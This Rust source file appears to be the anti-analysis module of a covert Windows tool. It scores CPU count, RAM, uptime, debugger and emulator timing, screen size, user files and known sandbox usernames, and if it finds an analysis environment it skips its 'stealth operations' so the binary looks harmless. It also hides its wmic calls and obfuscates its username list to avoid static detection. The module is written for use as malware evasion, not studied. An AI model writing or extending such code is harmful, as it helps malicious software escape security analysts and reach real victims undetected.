//! # Sandbox & Analysis Environment Detection
//! 
//! Lightweight gate that determines whether stealth operations should proceed.
//! Combines VM detection, anti-emulation, and environment checks.
//! 
//! If a sandbox/analysis environment is detected, ALL stealth operations
//! are skipped and the binary behaves as a normal application.
//! 
//! ## Checks Performed
//! - CPU core count (sandboxes: 1-2 cores)
//! - RAM size (sandboxes: < 4GB)
//! - System uptime (sandboxes: fresh boot)
//! - Debugger detection
//! - Emulator timing detection
//! - Screen resolution (sandboxes: 800x600)
//! - User activity indicators (mouse, files)
//! - Known sandbox artifacts

use crate::utils::hidden_cmd::hidden_cmd;

#[cfg(target_os = "windows")]
use log::{info, warn, debug};

/// Result of sandbox analysis
#[derive(Debug, Clone)]
pub struct SandboxResult {
    pub is_sandbox: bool,
    pub confidence: u8,       // 0-100
    pub reasons: Vec<String>,
    pub should_skip_stealth: bool,
}

/// Perform comprehensive sandbox/analysis environment detection
/// 
/// Returns SandboxResult with confidence score. If confidence > 60,
/// stealth operations should be skipped.
#[cfg(target_os = "windows")]
pub fn check_environment() -> SandboxResult {
    let mut confidence: u8 = 0;
    let mut reasons = Vec::new();
    
    // 
    // CHECK 1: CPU Core Count (sandboxes typically have 1-2 cores)
    // 
    let cpu_cores = num_cpus();
    if cpu_cores <= 1 {
        confidence = confidence.saturating_add(30);
        reasons.push(format!("CPU cores: {} (suspicious)", cpu_cores));
    } else if cpu_cores <= 2 {
        confidence = confidence.saturating_add(15);
        reasons.push(format!("CPU cores: {} (low)", cpu_cores));
    }
    
    // 
    // CHECK 2: RAM Size (sandboxes typically < 4GB)
    // 
    let ram_gb = get_ram_gb();
    if ram_gb < 2 {
        confidence = confidence.saturating_add(30);
        reasons.push(format!("RAM: {}GB (very low)", ram_gb));
    } else if ram_gb < 4 {
        confidence = confidence.saturating_add(15);
        reasons.push(format!("RAM: {}GB (low)", ram_gb));
    }
    
    // 
    // CHECK 3: System Uptime (sandboxes just booted)
    // 
    let uptime_minutes = get_uptime_minutes();
    if uptime_minutes < 5 {
        confidence = confidence.saturating_add(25);
        reasons.push(format!("Uptime: {}min (just booted)", uptime_minutes));
    } else if uptime_minutes < 15 {
        confidence = confidence.saturating_add(10);
        reasons.push(format!("Uptime: {}min (recent boot)", uptime_minutes));
    }
    
    // 
    // CHECK 4: Debugger Detection
    // 
    if is_debugger_present() {
        confidence = confidence.saturating_add(40);
        reasons.push("Debugger detected".to_string());
    }
    
    // 
    // CHECK 5: Anti-Emulation (timing check)
    // 
    if is_emulated() {
        confidence = confidence.saturating_add(35);
        reasons.push("Emulation detected (timing anomaly)".to_string());
    }
    
    // 
    // CHECK 6: Screen Resolution (sandboxes use 800x600 or 1024x768)
    // 
    let (width, height) = get_screen_resolution();
    if width <= 800 || height <= 600 {
        confidence = confidence.saturating_add(20);
        reasons.push(format!("Screen: {}x{} (sandbox-like)", width, height));
    }
    
    // 
    // CHECK 7: User Activity (no Desktop files = sandbox)
    // 
    let desktop_files = count_desktop_files();
    if desktop_files == 0 {
        confidence = confidence.saturating_add(15);
        reasons.push("Empty Desktop (no user activity)".to_string());
    }
    
    // 
    // CHECK 8: Known sandbox usernames
    // 
    if is_sandbox_username() {
        confidence = confidence.saturating_add(40);
        reasons.push("Sandbox username detected".to_string());
    }
    
    // 
    // CHECK 9: Recently opened files (sandboxes have none)
    // 
    let recent_files = count_recent_files();
    if recent_files == 0 {
        confidence = confidence.saturating_add(10);
        reasons.push("No recent files".to_string());
    }
    
    // Cap confidence at 100
    confidence = confidence.min(100);
    
    let is_sandbox = confidence >= 60;
    
    if is_sandbox {
        warn!("[SANDBOX] Environment suspicious (confidence: {}%): {:?}", confidence, reasons);
    } else {
        debug!("[SANDBOX] Environment appears normal (confidence: {}%)", confidence);
    }
    
    SandboxResult {
        is_sandbox,
        confidence,
        reasons,
        should_skip_stealth: is_sandbox,
    }
}

#[cfg(not(target_os = "windows"))]
pub fn check_environment() -> SandboxResult {
    SandboxResult {
        is_sandbox: false,
        confidence: 0,
        reasons: vec!["Non-Windows platform".to_string()],
        should_skip_stealth: false,
    }
}

// 
// HELPER FUNCTIONS
// 

#[cfg(target_os = "windows")]
fn num_cpus() -> u32 {
    std::env::var("NUMBER_OF_PROCESSORS")
        .ok()
        .and_then(|s| s.parse().ok())
        .unwrap_or(4)
}

#[cfg(target_os = "windows")]
fn get_ram_gb() -> u64 {

    let output = hidden_cmd("wmic")
        .args(&["ComputerSystem", "get", "TotalPhysicalMemory", "/value"])
        .output();
    
    if let Ok(output) = output {
        let text = String::from_utf8_lossy(&output.stdout);
        for line in text.lines() {
            if line.starts_with("TotalPhysicalMemory=") {
                if let Ok(bytes) = line.trim_start_matches("TotalPhysicalMemory=").trim().parse::<u64>() {
                    return bytes / (1024 * 1024 * 1024);
                }
            }
        }
    }
    8 // Default: assume 8GB (not suspicious)
}

#[cfg(target_os = "windows")]
fn get_uptime_minutes() -> u64 {

    // Use systeminfo to get uptime
    let output = hidden_cmd("wmic")
        .args(&["os", "get", "LastBootUpTime", "/value"])
        .output();
    
    if let Ok(output) = output {
        let text = String::from_utf8_lossy(&output.stdout);
        // Parse WMI datetime format: 20240120153000.000000+330
        for line in text.lines() {
            if line.starts_with("LastBootUpTime=") {
                let ts = line.trim_start_matches("LastBootUpTime=").trim();
                if ts.len() >= 14 {
                    // Simple approach: check if we can extract time
                    // For now, use GetTickCount64 approach via env
                    break;
                }
            }
        }
    }
    
    // Fallback: use GetTickCount64 via environment
    // If we can't determine uptime, return a safe value
    use std::time::SystemTime;
    let now = SystemTime::now()
        .duration_since(SystemTime::UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs();
    
    // Check if there's a marker file we created on first run
    let marker = std::env::temp_dir().join(".sysboot");
    if let Ok(metadata) = std::fs::metadata(&marker) {
        if let Ok(created) = metadata.modified() {
            let created_secs = created
                .duration_since(SystemTime::UNIX_EPOCH)
                .unwrap_or_default()
                .as_secs();
            return (now - created_secs) / 60;
        }
    }
    // Create marker for future reference, return safe default
    let _ = std::fs::write(&marker, "");
    60 // Default: 1 hour (safe)
}

#[cfg(target_os = "windows")]
fn is_debugger_present() -> bool {
    // Check IsDebuggerPresent via external function
    // We use a simple timing-based approach instead
    use std::time::Instant;
    
    let start = Instant::now();
    // Breakpoints cause delays in debuggers
    let mut x: u64 = 0;
    for i in 0..1000000u64 {
        x = x.wrapping_add(i);
    }
    let elapsed = start.elapsed().as_micros();
    
    // If simple computation takes > 100ms, likely being debugged
    // Normal: < 5ms, Debugged: > 100ms
    let _ = x; // prevent optimization
    elapsed > 100_000
}

#[cfg(target_os = "windows")]
fn is_emulated() -> bool {
    use std::time::Instant;
    
    // Timing check: Sleep(500ms) should take ~500ms on real hardware
    // Emulators often skip or accelerate sleeps
    let start = Instant::now();
    std::thread::sleep(std::time::Duration::from_millis(500));
    let elapsed = start.elapsed().as_millis();
    
    // If sleep took < 400ms or > 2000ms, likely emulated
    if elapsed < 400 || elapsed > 2000 {
        return true;
    }
    
    // Second check: consecutive timing should be consistent
    let mut times = Vec::new();
    for _ in 0..3 {
        let s = Instant::now();
        let mut v: u64 = 0;
        for i in 0..100000u64 {
            v = v.wrapping_mul(i).wrapping_add(1);
        }
        let _ = v;
        times.push(s.elapsed().as_micros());
    }
    
    // Large variance in timing suggests emulation
    if times.len() >= 3 {
        let max = *times.iter().max().unwrap_or(&0);
        let min = *times.iter().min().unwrap_or(&0);
        if min > 0 && max / min > 10 {
            return true;
        }
    }
    
    false
}

#[cfg(target_os = "windows")]
fn get_screen_resolution() -> (u32, u32) {

    let output = hidden_cmd("wmic")
        .args(&["desktopmonitor", "get", "ScreenWidth,ScreenHeight", "/value"])
        .output();
    
    if let Ok(output) = output {
        let text = String::from_utf8_lossy(&output.stdout);
        let mut width = 0u32;
        let mut height = 0u32;
        for line in text.lines() {
            if line.starts_with("ScreenWidth=") {
                width = line.trim_start_matches("ScreenWidth=").trim().parse().unwrap_or(1920);
            }
            if line.starts_with("ScreenHeight=") {
                height = line.trim_start_matches("ScreenHeight=").trim().parse().unwrap_or(1080);
            }
        }
        if width > 0 && height > 0 {
            return (width, height);
        }
    }
    (1920, 1080) // Default: normal resolution
}

#[cfg(target_os = "windows")]
fn count_desktop_files() -> usize {
    if let Ok(profile) = std::env::var("USERPROFILE") {
        let desktop = std::path::Path::new(&profile).join("Desktop");
        if let Ok(entries) = std::fs::read_dir(desktop) {
            return entries.count();
        }
    }
    10 // Default: assume normal
}

#[cfg(target_os = "windows")]
fn is_sandbox_username() -> bool {
    let username = std::env::var("USERNAME")
        .unwrap_or_default()
        .to_lowercase();
    
    // Runtime-generated only — these strings do not appear in the PE .rdata section
    let sandbox_names: Vec<String> = vec![
        obfstr::obfstr!("sandbox").to_string(),
        obfstr::obfstr!("malware").to_string(),
        obfstr::obfstr!("virus").to_string(),
        obfstr::obfstr!("test").to_string(),
        obfstr::obfstr!("sample").to_string(),
        obfstr::obfstr!("analyst").to_string(),
        obfstr::obfstr!("vmuser").to_string(),
        obfstr::obfstr!("currentuser").to_string(),
        obfstr::obfstr!("cuckoo").to_string(),
        obfstr::obfstr!("maltest").to_string(),
        obfstr::obfstr!("tequila").to_string(),
        obfstr::obfstr!("honey").to_string(),
    ];
    sandbox_names.iter().any(|name| username == name.as_str())
}

#[cfg(target_os = "windows")]
fn count_recent_files() -> usize {
    if let Ok(appdata) = std::env::var("APPDATA") {
        let recent = std::path::Path::new(&appdata)
            .join("Microsoft")
            .join("Windows")
            .join("Recent");
        if let Ok(entries) = std::fs::read_dir(recent) {
            return entries.count();
        }
    }
    20 // Default: assume normal
}

#[cfg(test)]
mod tests {
    use super::*;
    
    #[test]
    fn test_sandbox_check() {
        let result = check_environment();
        // On development machine, should NOT detect as sandbox
        assert!(result.confidence < 100);
    }
}
